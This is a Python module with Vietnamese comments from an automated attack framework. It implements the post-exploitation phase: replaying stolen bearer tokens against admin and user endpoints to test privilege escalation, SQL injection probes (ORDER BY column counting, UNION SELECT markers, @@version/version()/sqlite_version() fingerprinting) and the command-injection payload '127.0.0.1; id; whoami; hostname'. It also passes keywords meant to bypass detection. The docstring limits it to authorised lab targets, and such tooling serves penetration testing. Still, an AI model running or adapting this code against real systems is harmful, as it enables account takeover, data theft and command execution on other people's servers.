# -*- coding: utf-8 -*-
"""Pha nối chuỗi sau khai thác (post-exploitation chaining).

Trước đây campaign dừng ở "chứng minh có lỗ hổng + in preview": token
chiếm được ở bước 1 không được mang sang bước 2, SQLi không được dò
ngữ cảnh (số cột, loại DB) như sqlmap vẫn làm. Module này chạy SAU
vòng đột biến chính, chỉ trên các case đã bypass/xác nhận khai thác:

1. Token chaining: mang token thu hoạch được đi gọi endpoint định
   danh (/me, /profile), endpoint admin (leo thang quyền) và endpoint
   danh sách (dump dữ liệu) — so sánh có token vs không token.
2. SQLi context probe: ORDER BY tăng dần để đếm số cột, UNION SELECT
   NULL... kèm marker để xác nhận cột hiển thị, payload fingerprint
   version() / @@version / sqlite_version() để nhận diện DB.
3. Command injection deepening: payload lệnh sâu hơn (id; whoami;
   hostname) qua đúng case đã xác nhận.

Mọi bước đều ghi telemetry (status, bằng chứng rút gọn, token đã che)
vào report; giới hạn số request mỗi case để không biến campaign thành
scan vô hạn. Chỉ chạy trên target lab được operator chỉ định — cùng
phạm vi ủy quyền với campaign chính.
"""
from __future__ import annotations

import logging
import re
from typing import Any

from .feedback import extract_secrets, redact_secrets
from .tools import build_request_parts, confirm_exploitation

logger = logging.getLogger("attack_lab.chain")

# Endpoint định danh thường gặp để kiểm chứng token chiếm được.
_IDENTITY_PATHS = (
    "/api/v1/vulnerable/users/me/",
    "/api/v1/vulnerable/auth/me/",
    "/api/v1/vulnerable/users/profile/",
    "/api/users/me/",
    "/api/auth/me/",
    "/users/me/",
    "/auth/me/",
    "/profile/",
)

_UNION_MARKER = "PBL6UNION7f3a"
_MAX_ORDER_BY = 12


def _evidence(body: str, limit: int = 240) -> str:
    text = re.sub(r"\s+", " ", body or "").strip()
    return text[:limit]


def _dispatch(dispatcher: Any, method: str, path: str, **kwargs: Any) -> Any:
    return dispatcher.dispatch(method=method, path=path, **kwargs)


def _anonymous_dispatcher(dispatcher: Any) -> tuple[Any, bool]:
    """Dispatcher riêng cho request anon: KHÔNG gắn auth token/cookie phiên.

    Gửi request "anon" qua dispatcher chính (đang gắn AuthSession + cookie
    jar) thì anon thực chất vẫn là authed, access_gained luôn False.
    Trả (dispatcher_anon, cần_đóng). Dispatcher giả trong test không có
    base_url thì dùng lại chính nó.
    """
    base_url = getattr(dispatcher, "base_url", None)
    if not base_url:
        return dispatcher, False
    from .tools import HttpDispatcher

    anon = HttpDispatcher(
        base_url=base_url,
        proxy_prefix=getattr(dispatcher, "proxy_prefix", "") or "",
        timeout=getattr(dispatcher, "timeout", 5.0),
    )
    return anon, True


def probe_token_chain(
    dispatcher: Any,
    token: str,
    candidate_paths: list[str],
    *,
    max_requests: int = 12,
) -> list[dict[str, Any]]:
    """Mang token chiếm được đi thử identity/admin/list endpoint.

    candidate_paths: endpoint thật của campaign (ưu tiên path chứa
    admin/users/orders) + danh sách identity mặc định. Mỗi path gọi
    2 lần (không token / có token) để kết luận token có mở thêm quyền
    hay không, thay vì chỉ thấy 200 rồi đoán.
    """
    steps: list[dict[str, Any]] = []
    seen: set[str] = set()
    ordered: list[str] = []
    for path in list(_IDENTITY_PATHS) + candidate_paths:
        norm = "/" + str(path).lstrip("/")
        if "{" in norm or norm in seen:
            continue
        seen.add(norm)
        ordered.append(norm)
    # Ưu tiên path có giá trị leo thang/dump trước khi cắt ngân sách.
    def _rank(p: str) -> int:
        low = p.lower()
        if "admin" in low:
            return 0
        if any(k in low for k in ("users", "orders", "customers")):
            return 1
        if any(k in low for k in ("me", "profile")):
            return 2
        return 3

    ordered.sort(key=_rank)
    budget = max_requests
    anon_dispatcher, _close_anon = _anonymous_dispatcher(dispatcher)
    try:
        return _probe_token_chain_inner(dispatcher, anon_dispatcher, token, ordered, budget, steps, _rank)
    finally:
        if _close_anon:
            anon_dispatcher.close()


def _probe_token_chain_inner(dispatcher, anon_dispatcher, token, ordered, budget, steps, _rank):
    for path in ordered:
        if budget < 2:
            break
        budget -= 2
        try:
            anon = _dispatch(anon_dispatcher, "GET", path)
            authed = _dispatch(
                dispatcher, "GET", path,
                headers={"Authorization": f"Bearer {token}"},
            )
        except Exception as exc:  # dispatcher lỗi mạng: ghi nhận, đi tiếp
            steps.append({"step": "token_chain", "path": path, "error": str(exc)})
            continue
        gained = (
            200 <= authed.status_code < 300
            and not authed.is_blocked
            and not (200 <= anon.status_code < 300 and not anon.is_blocked)
        )
        identity = extract_secrets(authed.response_body) if gained else {}
        steps.append(
            {
                "step": "token_chain",
                "path": path,
                "anon_status": anon.status_code,
                "authed_status": authed.status_code,
                "access_gained": gained,
                "identity": redact_secrets(identity) if identity else None,
                "evidence": _evidence(authed.response_body) if gained else "",
            }
        )
        if gained and _rank(path) == 0:
            steps[-1]["privilege_escalation"] = True
    return steps


def _sqli_case_payload(dispatcher: Any, case: dict[str, Any], payload: str) -> Any:
    _, path, params, json_data, form_data, files, content, headers = build_request_parts(case, payload)
    return dispatcher.dispatch(
        method=str(case.get("method") or "GET").upper(),
        path=path,
        params=params,
        json_data=json_data,
        data=form_data,
        content=content,
        headers=headers,
        files=files,
        bypass_detection_keywords=case.get("bypass_keywords", []),
    )


def probe_sqli_context(
    dispatcher: Any,
    case: dict[str, Any],
    *,
    max_columns: int = _MAX_ORDER_BY,
) -> dict[str, Any]:
    """Dò ngữ cảnh SQLi: số cột (ORDER BY), cột hiển thị (UNION marker),
    loại DB (fingerprint). Trả dict telemetry, không raise."""
    result: dict[str, Any] = {
        "step": "sqli_context",
        "endpoint": case.get("endpoint"),
        "param": case.get("param_name"),
        "column_count": None,
        "union_marker_visible": False,
        "db_fingerprint": None,
        "requests": 0,
    }
    base_value = "1"
    try:
        baseline = _sqli_case_payload(dispatcher, case, base_value)
        result["requests"] += 1
    except Exception as exc:
        result["error"] = str(exc)
        return result
    baseline_sig = (baseline.status_code, len(baseline.response_body or ""))

    def _looks_like_error(res: Any) -> bool:
        body = (res.response_body or "").lower()
        if res.status_code >= 500:
            return True
        if any(s in body for s in ("unknown column", "order by", "sql syntax", "syntax error", "operationalerror", "programmingerror")):
            return True
        # Lệch hẳn baseline (status khác hoặc body ngắn đi rõ rệt) cũng là
        # dấu hiệu ORDER BY vượt số cột ở nhiều stack trả 400/404.
        return res.status_code != baseline_sig[0] and res.status_code not in (403, 429)

    columns: int | None = None
    for n in range(1, max_columns + 1):
        try:
            res = _sqli_case_payload(dispatcher, case, f"{base_value}' ORDER BY {n}-- -")
            result["requests"] += 1
        except Exception as exc:
            result["error"] = str(exc)
            return result
        if res.is_blocked:
            result["blocked_at_order_by"] = n
            return result
        if _looks_like_error(res):
            columns = n - 1 if n > 1 else None
            break
    else:
        # ORDER BY tới max vẫn không lỗi: endpoint an toàn (ORM/parameterized),
        # payload không tới được SQL, hoặc số cột > max — cả ba đều KHÔNG
        # kết luận được column_count. Báo indeterminate thay vì bịa = max
        # rồi bắn UNION vô ích.
        result["column_count"] = None
        result["indeterminate"] = (
            f"ORDER BY 1..{max_columns} không gây lỗi: không xác định được số cột "
            "(endpoint có thể đã parameterized/an toàn)"
        )
        return result
    result["column_count"] = columns

    if columns:
        nulls = ",".join(["NULL"] * columns)
        marker_payload = f"{base_value}' UNION SELECT {nulls}-- -".replace("NULL", f"'{_UNION_MARKER}'", 1)
        try:
            res = _sqli_case_payload(dispatcher, case, marker_payload)
            result["requests"] += 1
            result["union_marker_visible"] = _UNION_MARKER in (res.response_body or "")
            result["union_status"] = res.status_code
        except Exception as exc:
            result["error"] = str(exc)
            return result

        fingerprints = (
            ("mysql/mariadb", f"{base_value}' UNION SELECT {','.join(['@@version'] + ['NULL'] * (columns - 1))}-- -",
             re.compile(r"\d+\.\d+\.\d+.*(?:MariaDB|MySQL)", re.IGNORECASE)),
            ("postgresql", f"{base_value}' UNION SELECT {','.join(['version()'] + ['NULL'] * (columns - 1))}-- -",
             re.compile(r"PostgreSQL \d+", re.IGNORECASE)),
            ("sqlite", f"{base_value}' UNION SELECT {','.join(['sqlite_version()'] + ['NULL'] * (columns - 1))}-- -",
             re.compile(r"(?<![\d.])\d+\.\d+\.\d+(?![\d.])")),
        )
        for db_name, payload, sign in fingerprints:
            try:
                res = _sqli_case_payload(dispatcher, case, payload)
                result["requests"] += 1
            except Exception:
                continue
            if res.is_blocked:
                continue
            match = sign.search(res.response_body or "")
            # Version-like string có sẵn trong baseline (vd số phiên bản
            # app) không phải fingerprint DB.
            if match and match.group(0) in (baseline.response_body or ""):
                match = None
            if match:
                result["db_fingerprint"] = {"db": db_name, "evidence": _evidence(match.group(0), 120)}
                break
    return result


def probe_cmd_deepening(dispatcher: Any, case: dict[str, Any]) -> dict[str, Any]:
    """Đào sâu command injection đã xác nhận: id + whoami + hostname."""
    payload = "127.0.0.1; id; whoami; hostname"
    step: dict[str, Any] = {"step": "cmd_deepening", "endpoint": case.get("endpoint"), "payload": payload}
    try:
        _, path, params, json_data, form_data, files, content, headers = build_request_parts(case, payload)
        res = dispatcher.dispatch(
            method=str(case.get("method") or "POST").upper(),
            path=path, params=params, json_data=json_data, data=form_data,
            content=content, headers=headers, files=files,
            bypass_detection_keywords=case.get("bypass_keywords", []),
        )
    except Exception as exc:
        step["error"] = str(exc)
        return step
    step["status_code"] = res.status_code
    step["confirmed"] = confirm_exploitation(
        str(case.get("family") or "COMMAND_INJECTION"), payload,
        res.response_body, status_code=res.status_code,
    )
    step["evidence"] = _evidence(res.response_body, 400)
    return step


def run_post_exploitation(
    dispatcher: Any,
    cases: list[dict[str, Any]],
    results: list[dict[str, Any]],
    *,
    max_cases: int = 6,
) -> dict[str, Any]:
    """Chạy pha nối chuỗi trên các case thành công; trả report dict.

    Token thô chỉ sống trong bộ nhớ của pha này: kết quả case mang
    ``harvested_secrets`` (có token thật) sẽ bị che ngay tại đây sau
    khi dùng, để report ghi ra đĩa không chứa token chiếm được.
    """
    report: dict[str, Any] = {"steps": [], "cases_chained": 0}
    case_by_key = {
        (c.get("endpoint"), c.get("method"), c.get("family"), c.get("param_name")): c
        for c in cases
    }
    candidate_paths = sorted({str(c.get("endpoint")) for c in cases if c.get("endpoint")})
    chained = 0
    for res in results:
        secrets = res.pop("harvested_secrets", None) or {}
        if secrets:
            res["harvested_secrets"] = redact_secrets(secrets)
        if chained >= max_cases:
            continue
        if not (res.get("success") or res.get("exploitation_confirmed")):
            continue
        case = case_by_key.get(
            (res.get("endpoint"), res.get("method"), res.get("family"), res.get("target_param"))
        )
        if case is not None and res.get("final_extra_fields") is not None:
            # Case gốc chưa có field đã vá 400/422 + CSRF token thu được
            # trong vòng chính; probe nối chuỗi dùng bản đã vá nếu không
            # sẽ ăn lại 400/403.
            case = dict(case)
            case["extra_fields"] = dict(res["final_extra_fields"])
        family = str(res.get("family") or "").upper()
        steps_before = len(report["steps"])
        token = secrets.get("token")
        if token:
            report["steps"].extend(probe_token_chain(dispatcher, token, candidate_paths))
        if case is not None and ("SQL" in family or "AUTH_BYPASS" in family):
            report["steps"].append(probe_sqli_context(dispatcher, case))
        if case is not None and ("CMD" in family or "COMMAND" in family) and res.get("exploitation_confirmed"):
            report["steps"].append(probe_cmd_deepening(dispatcher, case))
        if len(report["steps"]) > steps_before:
            chained += 1
    report["cases_chained"] = chained
    report["access_gained"] = [
        s["path"] for s in report["steps"] if s.get("access_gained")
    ]
    return report
